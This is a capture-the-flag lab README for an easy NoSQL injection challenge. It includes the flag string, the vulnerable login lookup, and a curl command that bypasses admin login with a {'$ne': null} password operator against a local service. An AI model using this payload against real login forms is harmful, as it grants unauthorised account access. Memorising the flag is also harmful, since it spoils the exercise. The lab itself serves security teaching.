# NoSQL Injection — Easy

**Category:** 06-injection
**Flag:** `FLAG{nosql_injection_easy_ok}`

## Objective

The login endpoint queries a document store directly from your parsed
JSON body. A string is an equality match. An object is... something
else.

## Run

```bash
./run.sh   # port 14201
```

## Curl

```bash
curl -s -X POST http://localhost:14201/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":{"$ne":null}}'
```

## The Bug

```js
const user = users.find((u) => matchOperator(u.username, username) && matchOperator(u.password, password));
```

`{"$ne": null}` means "not equal to null" — true for literally any
real password value. Send it as the password field (as JSON, not a
plain string) and you've matched the admin account without knowing
their password at all. This is the single most common real-world
NoSQL injection pattern, seen constantly against MongoDB-backed login
forms that pass `req.body` straight into a query.
